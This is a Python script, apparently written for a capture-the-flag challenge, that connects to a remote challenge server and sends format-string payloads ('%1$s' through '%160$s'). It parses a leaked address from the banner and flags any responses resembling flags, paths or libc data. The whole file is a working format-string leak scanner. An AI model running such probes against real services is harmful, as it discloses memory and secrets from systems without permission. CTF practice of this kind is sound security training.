#!/usr/bin/env python3
import socket
import re
import time

HOST = "challs.scriptsorcerers.xyz"
PORT = 10219

def recv_until(sock, token=b"Enter input: ", timeout=3):
    sock.settimeout(timeout)
    data = b""
    try:
        while token not in data:
            chunk = sock.recv(4096)
            if not chunk:
                break
            data += chunk
    except Exception:
        pass
    return data

def one(payload: bytes):
    s = socket.create_connection((HOST, PORT), timeout=5)
    banner = recv_until(s)

    m = re.search(rb"stdin\): (0x[0-9a-fA-F]+)", banner)
    gift = int(m.group(1), 16) if m else None

    s.sendall(payload + b"\n")
    time.sleep(0.15)

    out = recv_until(s)
    s.close()

    out = out.replace(b"Enter input: ", b"")
    return gift, out.strip()

print("[+] trying %<idx>$s string leaks")
for i in range(1, 161):
    payload = f"%{i}$s".encode()
    try:
        gift, out = one(payload)

        printable = out.decode("latin-1", errors="replace")
        interesting = any(x in printable.lower() for x in [
            "script", "ctf", "flag", "{", "}", "/home", "/app", "chall", "leak", "libc"
        ])

        if out and out != b"(null)":
            mark = " <==" if interesting else ""
            print(f"{i:03d}: {printable!r}{mark}")

    except Exception as e:
        print(f"{i:03d}: ERR {e}")